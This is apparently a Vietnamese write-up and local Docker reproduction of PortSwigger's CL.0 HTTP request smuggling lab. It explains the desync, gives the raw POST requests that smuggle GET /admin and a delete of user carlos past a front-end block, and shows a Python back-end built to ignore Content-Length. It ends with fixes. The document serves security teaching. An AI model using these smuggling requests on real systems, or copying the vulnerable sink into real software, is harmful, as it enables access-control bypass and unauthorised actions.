# Lab: CL.0 request smuggling (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + Docker, front-end/back-end CL.0 tự viết)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** tìm endpoint mà back-end **bỏ qua `Content-Length`** (lỗ hổng CL.0), smuggle một request để truy cập `/admin`, rồi xóa user `carlos`.
> **Kiến thức nền:** [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling). Dựa trên nghiên cứu *[Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks)* của PortSwigger.

Bản tái hiện thực hành, white-box: thay vì nghịch `Transfer-Encoding: chunked`, dạng desync này **không cần sửa bất kỳ header nào** — `Content-Length` hoàn toàn chính xác. Chỉ là back-end bỏ qua nó ở một số endpoint, khiến body của request trước trở thành request tiếp theo. Bạn probe để tìm ra endpoint CL.0, rồi dùng nó để lẻn vào admin panel.

---

## 1. Chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `frontend` | http://academy.lvh.me:3500 | **Proxy chỉ đọc CL + chặn `/admin` + cache** — điểm tấn công |
| `backend` | nội bộ (`backend:3001`) | **bỏ qua `Content-Length` ở `/resources/*`** + admin panel |

Không Docker: `python backend.py` + `python frontend.py` (Python ≥ 3.11).

```bash
docker compose up --build -d
docker compose restart backend      # connection bị desync sau mỗi lần tấn công
docker compose logs -f backend
```

---

## 2. CL.0 là gì?

CL.TE / TE.CL dựa vào việc hai server **đóng khung body khác nhau**. CL.0 thì khác hẳn: **không có header nào bị sửa**.

- **Front-end** đọc body theo `Content-Length` chuẩn, chính xác.
- **Back-end** — ở một số endpoint (thường là những nơi không mong đợi body: static file, redirect tầng server) — **bỏ qua `Content-Length`** và coi request kết thúc ngay sau headers (như thể CL = 0).

Vì vậy, các byte nằm sau headers ("body") không bao giờ được back-end tiêu thụ. Chúng nằm trong buffer của connection và được parse thành **đầu của request kế tiếp** trên cùng kết nối keep-alive. Đó chính là desync.

Endpoint lỗ hổng trong lab này: **static file dưới `/resources`** (đúng gợi ý chính thức). Ngoài ra front-end **chặn `GET /admin`** với client bên ngoài ("admin interface is local-only") — nên request admin phải được smuggle để đi vòng qua front-end tới back-end.

```
front-end (:3500)                 back-end (:3001)
• đóng khung body bằng CL          • /resources/* : BỎ QUA Content-Length
• chặn /admin với client ngoài     • phục vụ /admin, /admin/delete?username=
• một upstream connection mỗi client
```

| Server | Hành vi với POST /resources có body | Kết quả |
|---|---|---|
| front-end | đọc CL byte, forward | ranh giới request tại CL |
| back-end | bỏ qua CL, trả lời sau headers | body nằm lại buffer = request kế |

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận `/admin` bị chặn

```
GET /admin   → 403 Forbidden  "Admin interface is local-only"
```

### Bước 2 — probe các endpoint tìm CL.0

Gửi POST có body là một **phần request** (không có CRLF cuối — request follow-up sẽ bổ sung cho đủ), rồi gửi tiếp một follow-up request **trên cùng kết nối** (gửi nhóm "in sequence, single connection"):

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Type: application/x-www-form-urlencoded
Content-Length: 36        ← độ dài chính xác, không sửa gì
Connection: keep-alive

GET /hopefully404 HTTP/1.1
Foo: x
```

Rồi:

```http
GET / HTTP/1.1
Host: academy.lvh.me:3500
```

Follow-up request trả về **404 của prefix bị smuggle** — nghĩa là back-end đã coi body POST là đầu request kế. Đó là dấu hiệu CL.0 (endpoint không lỗ hổng sẽ trả lời follow-up bình thường).

### Bước 3 — smuggle `/admin`

Chỉnh prefix hướng tới admin panel:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Length: 30
Connection: keep-alive

GET /admin HTTP/1.1
Foo: x
```

Follow-up → **200 OK, admin panel hiện ra** (nút Delete cho từng user). Front-end không thấy request admin vì nó nằm trong body POST → **chặn `/admin` bị vượt qua**.

### Bước 4 — xóa carlos và hoàn thành

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Length: 47
Connection: keep-alive

GET /admin/delete?username=carlos HTTP/1.1
Foo: x
```

Follow-up → **200 OK "User carlos deleted."** Vào lại trang chủ → banner solved.

Transcript thô ([evidence/raw-cl0-transcript.txt](evidence/raw-cl0-transcript.txt)):

```text
[0] GET /admin trực tiếp                   -> 403 Forbidden (local-only)
[1] POST /resources + follow-up GET /      -> 404 (smuggled /hopefully404)  CL.0 confirmed
[2] POST /resources + follow-up            -> 200 Admin panel (bypass chặn)
[3] POST /resources + follow-up            -> 200 "User carlos deleted."
[4] GET /                                  -> 200 solved banner
```

> ⚠ Nhịp request quan trọng (gửi nhóm theo thứ tự trên một connection). Kết nối back-end desync sau mỗi lần công — `docker compose restart backend` cho bạn khởi đầu sạch giữa các lần thử, giống lab thật đòi hỏi lặp lại chuỗi vài lần.

---

## 4. White-box: code lỗ hổng trông thế nào

Toàn bộ trong [`frontend.py`](frontend.py) và [`backend.py`](backend.py) + [`http_io.py`](http_io.py) dùng chung.

**Sink CL.0** (`backend.py` → `read_request`):

```python
def is_cl0(path):
    return path.startswith(CL0_PREFIXES)        # ("/resources",)

def read_request(conn):
    head = conn.read_head()                      # chỉ đọc headers
    ...
    if is_cl0(path):
        return start, headers, b"***CL0-IGNORED***", True   # ← KHÔNG đọc body
    body = read_body(conn, headers)              # endpoint thường đọc CL/TE
    return start, headers, body, False
```

Back-end trả lời request và **để nguyên body trong buffer**. Vì connection vẫn mở (keep-alive) và front-end tái sử dụng nó cho follow-up, các byte đó được parse thành đầu của request kế.

**Chặn admin** (`frontend.py`):

```python
if method.upper() == "GET" and path.startswith("/admin"):
    client.sendall(b"HTTP/1.1 403 Forbidden\r\n...")
    continue
```

Chặn nằm **chỉ ở front-end**; back-end phục vụ `/admin` tự do — chính vì vậy request bị smuggle (giấu trong body POST) vẫn tới được.

**Admin panel** (`backend.py` → `/admin`): render danh sách user + link Delete; `/admin/delete?username=carlos` đánh dấu carlos đã xóa; trang chủ hiện banner solved khi carlos không còn.

**Luồng dữ liệu tấn công:**

```
attacker                                    back-end (:3001)
   │  POST /resources/images/blog.svg
   │  body: "GET /admin/delete?username=carlos HTTP/1.1\r\nFoo: x"
   ▼
route(): is_cl0("/resources/...") → trả lời, KHÔNG đọc body
   │
   ▼  (follow-up đến trên cùng connection)
   │  body vẫn trong buffer → parse thành request kế
   ▼
GET /admin/delete?username=carlos
   → carlos đã xóa → trang chủ hiện solved banner
```

Khai thác cần ba điều kiện:

```text
Back-end bỏ qua Content-Length ở một endpoint (sink CL.0)
        +
Front-end chặn /admin nhưng forward body thô (bảo mật không nằm ở tầng app)
        +
Keep-alive giữ body chưa tiêu thụ cho request kế
        =
Smuggle request mà front-end không thấy, thẳng tới back-end
```

---

## 5. Ghi chú & trung thực

- **"Không sửa header"** là bài học chính: desync đến từ khác biệt *hành vi* (back-end giả định CL=0 ở static endpoint), không phải nhầm lẫn CL/TE. Nếu thấy follow-up bị trả lời bằng *prefix* của body trước — đó là dấu hiệu CL.0.
- **Elicit CL.0** (theo research paper): nếu không tìm thấy endpoint tự nhiên, thử request gây lỗi (server trả lời mà không đọc body), hoặc `Content-Length` bị obfuscate. Lab này dùng biến thể đơn giản: static file bỏ qua CL.
- Lab mô phỏng **một chuỗi tấn công trên một connection**; bản local mở một upstream connection cho mỗi connection client nên mỗi lần thử bắt đầu sạch (tương đương restart back-end).

---

## 6. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| Back-end | bỏ qua Content-Length ở một số endpoint | luôn đọc (hoặc đóng) body theo RFC 7230 §3.3.3; không để byte trong buffer |
| Front-end / proxy | forward body thô; tái dùng upstream connection | từ chối/đóng request mơ hồ; không tái dùng connection có body mà origin chưa đọc |
| Access control | `/admin` chặn ở proxy, app tin tưởng | thực thi phân quyền **ngay trong ứng dụng**, không chỉ ở biên |
| HTTP lifecycle | keep-alive chia sẻ giữa các client | `Connection: close` với traffic không tin cậy, hoặc khớp request/response chặt chẽ |

Phòng thủ sâu cho production:

- Chuẩn hóa request ở biên (loại các dạng CL kỳ lạ, luôn đọc hoặc từ chối body).
- Phân quyền admin ở app (session + role), không dựa trên IP/quy tắc biên.
- Ưu tiên HTTP/2 end-to-end và đóng connection origin khi nghi ngờ.

---

## 7. Checklist học tập

- [ ] Giải thích CL.0 khác CL.TE thế nào (không cần sửa header).
- [ ] Giải thích vì sao endpoint static (không mong body) là ứng viên CL.0 hàng đầu.
- [ ] Probe `/resources/*` và đọc dấu hiệu trong response follow-up (404 /hopefully404).
- [ ] Vượt qua chặn `/admin` của front-end bằng cách giấu request trong body.
- [ ] Xóa carlos bằng request admin bị smuggle và xác nhận solved banner.
- [ ] Giải thích vì sao phân quyền phải nằm trong ứng dụng, không chỉ ở biên.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../README.md). Nguồn: PortSwigger Web Security Academy — [CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser-desync/lab-cl0-request-smuggling). Dựa trên nghiên cứu PortSwigger — [Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks).*